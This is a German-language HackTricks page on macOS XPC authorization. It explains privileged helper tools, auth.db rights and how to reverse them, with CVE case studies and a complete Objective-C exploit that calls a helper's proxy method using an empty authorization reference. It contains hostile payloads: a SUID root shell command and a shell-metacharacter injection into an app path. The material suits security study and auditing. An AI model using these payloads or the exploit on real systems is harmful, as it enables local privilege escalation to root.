# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>macOS-XPC-Autorisierung

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC-Autorisierung

Apple bietet außerdem eine weitere Möglichkeit zu überprüfen, ob der verbindende Prozess die **Berechtigung zum Aufruf einer bereitgestellten XPC-Methode** hat.<sup>[[2]](#references)</sup>

Wenn eine Anwendung **Aktionen als privilegierter Benutzer ausführen** muss, installiert sie in der Regel statt die App als privilegierten Benutzer auszuführen ein HelperTool als XPC-Dienst mit Root-Rechten, das von der App aufgerufen werden kann, um diese Aktionen auszuführen. Die App, die den Dienst aufruft, sollte jedoch ausreichend autorisiert sein.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection gibt immer YES zurück

Ein Beispiel findet sich in [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). In `App/AppDelegate.m` wird versucht, eine Verbindung zum **HelperTool** **herzustellen** . In `HelperTool/HelperTool.m` prüft die Funktion **`shouldAcceptNewConnection`** **keine** der zuvor genannten Anforderungen. Sie gibt immer YES zurück:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Weitere Informationen zur korrekten Konfiguration dieser Prüfung:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Anwendungsberechtigungen

Beim Aufruf einer Methode des HelperTool findet jedoch eine gewisse **Autorisierungsprüfung statt**.

Die Funktion **`applicationDidFinishLaunching`** aus `App/AppDelegate.m` erstellt nach dem Start der App eine leere Autorisierungsreferenz. Das sollte immer funktionieren.\
Anschließend versucht sie, dieser Autorisierungsreferenz durch Aufruf von `setupAuthorizationRights` **einige Rechte hinzuzufügen** :

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Die Funktion `setupAuthorizationRights` aus `Common/Common.m` speichert die Rechte der Anwendung in der Autorisierungsdatenbank `/var/db/auth.db`. Beachten Sie, dass sie nur die Rechte hinzufügt, die noch nicht in der Datenbank vorhanden sind:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Die Funktion `enumerateRightsUsingBlock` wird verwendet, um die Anwendungsberechtigungen abzurufen, die in `commandInfo` definiert sind:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Das bedeutet, dass am Ende dieses Vorgangs die in `commandInfo` deklarierten Berechtigungen in `/var/db/auth.db` gespeichert werden. Für **jede Methode** , die eine **Authentifizierung erfordert**, enthält die Datenbank den **Berechtigungsnamen** und **`kCommandKeyAuthRightDefault`**. Letzteres **gibt an, wer dieses Recht erhalten kann**.<sup>[[1]](#references)</sup>

Es gibt verschiedene Bereiche, die festlegen, wer auf ein Recht zugreifen kann. Einige davon sind in [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) definiert (eine [vollständige Liste finden Sie hier](https://www.dssw.co.uk/reference/authorization-rights/)), zusammengefasst gilt jedoch Folgendes:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Name</th><th width="165">Wert</th><th>Beschreibung</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Jede Person</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Niemand</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Der aktuelle Benutzer muss Administrator sein (Mitglied der Administratorgruppe)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Fordere den Benutzer zur Authentifizierung auf.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Fordere den Benutzer zur Authentifizierung auf. Er muss Administrator sein (Mitglied der Administratorgruppe).</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Regeln festlegen</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Rechts zusätzliche Kommentare angeben</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Überprüfung von Berechtigungen

In `HelperTool/HelperTool.m` prüft die Funktion **`readLicenseKeyAuthorization`** mithilfe der Funktion **`checkAuthorization`**, ob der Aufrufer autorisiert ist, eine solche Methode **auszuführen** . Diese Funktion prüft, ob die vom aufrufenden Prozess gesendeten **authData** das **korrekte Format** haben. Anschließend prüft sie, **was erforderlich ist, um das Recht zu erhalten** , die jeweilige Methode aufzurufen. Wenn alles gut geht, ist der **zurückgegebene `error` gleich `nil`**]:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Um **die Voraussetzungen für das Recht zu prüfen** , diese Methode aufzurufen, überprüft `authorizationRightForCommand` das zuvor erwähnte Objekt **`commandInfo`** . Anschließend wird **`AuthorizationCopyRights`** aufgerufen, um zu prüfen, **ob der Aufrufer die Rechte** hat, die Funktion aufzurufen (beachten Sie, dass die Flags eine Interaktion mit dem Benutzer ermöglichen).<sup>[[1]](#references)[[3]](#references)</sup>

In diesem Fall ist für den Aufruf der Funktion `readLicenseKeyAuthorization` `kCommandKeyAuthRightDefault` auf `@kAuthorizationRuleClassAllow` gesetzt. Daher **kann jeder die Funktion aufrufen**.

### <span class="translation-source-anchor" id="db-information"></span>Datenbankinformationen

Es wurde erwähnt, dass diese Informationen in `/var/db/auth.db` gespeichert sind. Alle gespeicherten Regeln lassen sich folgendermaßen auflisten:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Anschließend können Sie mit folgendem Befehl auslesen, wer auf das Recht zugreifen kann:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Freizügige Rechte

**Alle Konfigurationen der Berechtigungen** finden Sie [**hier**](https://www.dssw.co.uk/reference/authorization-rights/). Die Kombinationen, für die keine Benutzerinteraktion erforderlich ist, wären jedoch:<sup>[[10]](#references)</sup>

1. **'Benutzer authentifizieren': 'false'**
   - Dies ist der direkteste Schlüssel. Ist er auf `false` gesetzt, bedeutet dies, dass ein Benutzer keine Authentifizierung vorlegen muss, um dieses Recht zu erhalten.
   - Dieser Schlüssel wird **in Kombination mit einem der beiden folgenden Schlüssel oder zur Angabe einer Gruppe verwendet** , der der Benutzer angehören muss.
2. **'allow-root': 'wahr'**
   - Wenn ein Benutzer als Root-Benutzer arbeitet (der erweiterte Berechtigungen hat) und dieser Schlüssel auf `true` gesetzt ist, kann der Root-Benutzer dieses Recht möglicherweise ohne weitere Authentifizierung erhalten. Allerdings ist für den Wechsel zum Root-Benutzer normalerweise bereits eine Authentifizierung erforderlich. Für die meisten Benutzer ist dies also kein Szenario „ohne Authentifizierung“.
3. **'Sitzungsinhaber': 'true'**
   - Ist der Schlüssel auf `true` gesetzt, erhält der Eigentümer der Sitzung (der aktuell angemeldete Benutzer) dieses Recht automatisch. Dadurch kann eine zusätzliche Authentifizierung entfallen, wenn der Benutzer bereits angemeldet ist.
4. **‚shared‘: ‚true‘**
   - Dieser Schlüssel gewährt keine Rechte ohne Authentifizierung. Ist er stattdessen auf `true` gesetzt, bedeutet dies, dass ein Recht nach erfolgter Authentifizierung von mehreren Prozessen gemeinsam genutzt werden kann, ohne dass sich jeder Prozess erneut authentifizieren muss. Die erstmalige Gewährung des Rechts würde jedoch weiterhin eine Authentifizierung erfordern, sofern sie nicht mit anderen Schlüsseln wie `'authenticate-user': 'false'` kombiniert wird.

Mit [**diesem Skript**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) können Sie die interessanten Rechte ermitteln:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Fallstudien zu Autorisierungsumgehungen

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Der privilegierte Mach-Dienst `com.acustica.HelperTool` akzeptiert jede Verbindung, und seine Routine `checkAuthorization:` ruft `AuthorizationCopyRights(NULL, …)` auf, sodass jeder 32-Byte-Blob akzeptiert wird. `executeCommand:authorization:withReply:` übergibt anschließend vom Angreifer kontrollierte, durch Kommas getrennte Zeichenfolgen als Root an `NSTask`, wodurch Nutzdaten wie die folgenden möglich sind:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

mühelos eine SUID-Root-Shell erstellen. Details in [diesem Bericht](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: Der Listener gibt immer YES zurück, und dasselbe Muster mit NULL bei `AuthorizationCopyRights` tritt in `checkAuthorization:` auf. Methode `exchangeAppWithReply:` hängt Angreifereingaben zweimal an eine `system()`-Zeichenfolge an, sodass das Einschleusen von Shell-Metazeichen in `appPath` (z. B. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) über den Mach-Dienst `com.plugin-alliance.pa-installationhelper` Root-Codeausführung ermöglicht. Weitere Informationen [hier](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor helper**: Bei der Ausführung eines Audits wird `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist` abgelegt, der Mach-Dienst `com.jamf.complianceeditor.helper` verfügbar gemacht, und `-executeScriptAt:arguments:then:` exportiert, ohne die `AuthorizationExternalForm` oder die Codesignatur des Aufrufers zu überprüfen. Ein trivialer Exploit erstellt mit `AuthorizationCreate` eine leere Referenz, verbindet sich mit `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` und ruft die Methode auf, um beliebige Binärdateien als Root auszuführen. Vollständige Reverse-Engineering-Notizen (plus PoC) finden sich in [Mykola Grymalyuks Bericht](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac helper**: FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 und 7.4.0–7.4.2 akzeptierten manipulierte XPC-Nachrichten, die einen privilegierten Helper ohne Autorisierungsprüfungen erreichten. Da der Helper seiner eigenen privilegierten `AuthorizationRef` vertraute, konnte jeder lokale Benutzer, der Nachrichten an den Dienst senden konnte, ihn dazu bringen, beliebige Konfigurationsänderungen oder Befehle als Root auszuführen. Details in [SentinelOnes Zusammenfassung der Sicherheitsmeldung](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Tipps für die schnelle Triage

- Wenn eine App sowohl eine GUI als auch einen Helper enthält, vergleiche ihre Codeanforderungen und prüfe, ob `shouldAcceptNewConnection` den Listener mit `-setCodeSigningRequirement:` absichert (oder `SecCodeCopySigningInformation` validiert). Fehlende Prüfungen führen oft zu Szenarien wie CWE-863, etwa im Jamf-Fall. Ein kurzer Blick darauf:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Vergleiche, was der Helper *glaubt* , autorisieren zu dürfen, mit dem, was der Client übermittelt. Setze beim Reverse Engineering einen Haltepunkt bei `AuthorizationCopyRights` und bestätige, dass die `AuthorizationRef` aus `AuthorizationCreateFromExternalForm` stammt (vom Client bereitgestellt) und nicht aus dem eigenen privilegierten Kontext des Helpers. Andernfalls hast du wahrscheinlich ein CWE-863-Muster gefunden, ähnlich den oben genannten Fällen.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Autorisierung im Reverse Engineering

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Prüfen, ob EvenBetterAuthorization verwendet wird

Wenn du die Funktion **`[HelperTool checkAuthorization:command:]`** findest, verwendet der Prozess wahrscheinlich das zuvor erwähnte Autorisierungsschema:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Wenn diese Funktion APIs wie `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` und `AuthorizationFree` aufruft, verwendet sie das Muster [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Prüfe **`/var/db/auth.db`** , um festzustellen, ob sich Berechtigungen für den Aufruf einer privilegierten Aktion ohne Benutzerinteraktion erlangen lassen.

### <span class="translation-source-anchor" id="protocol-communication"></span>Protokollkommunikation

Anschließend musst du das Protokollschema finden, um eine Kommunikation mit dem XPC-Dienst herstellen zu können.

Die Funktion **`shouldAcceptNewConnection`** gibt das exportierte Protokoll an:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

In diesem Fall entspricht es dem in EvenBetterAuthorizationSample, [**diese Zeile ansehen**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Wenn der Name des verwendeten Protokolls bekannt ist, lässt sich die **Headerdefinition ausgeben** mit:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Zuletzt müssen wir noch den **Namen des exponierten Mach-Dienstes** kennen, um eine Kommunikation mit ihm aufzubauen. Diesen können wir auf verschiedene Arten herausfinden:

- In **`[HelperTool init]`** , wo der verwendete Mach-Dienst zu sehen ist:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- In der launchd-Plist:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Exploit-Beispiel

In diesem Beispiel wird Folgendes erstellt:

- Die Protokolldefinition mit den Funktionen
- Eine leere Autorisierung, mit der der Zugriff angefordert werden kann
- Eine Verbindung zum XPC-Dienst
- Ein Aufruf der Funktion, wenn die Verbindung erfolgreich war

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Weitere missbrauchte XPC-Hilfsprogramme für privilegierte Vorgänge

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([Spiegel auf GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Developer — Autorisierungsdienste](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Developer – `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Privilegienausweitung im Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: Privilegienausweitungsfehler in FortiClient für Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – Lokale Privilegienausweitung über den Acustica Audio HelperTool-XPC-Dienst in Aquarius Desktop unter macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Lokale Privilegienausweitung über den InstallationHelper-XPC-Dienst von Plugin Alliance](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Privilegienausweitung im Apple-EndpointSecurity-Framework (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Apples Open Source — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Referenz zu Autorisierungsrechten (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
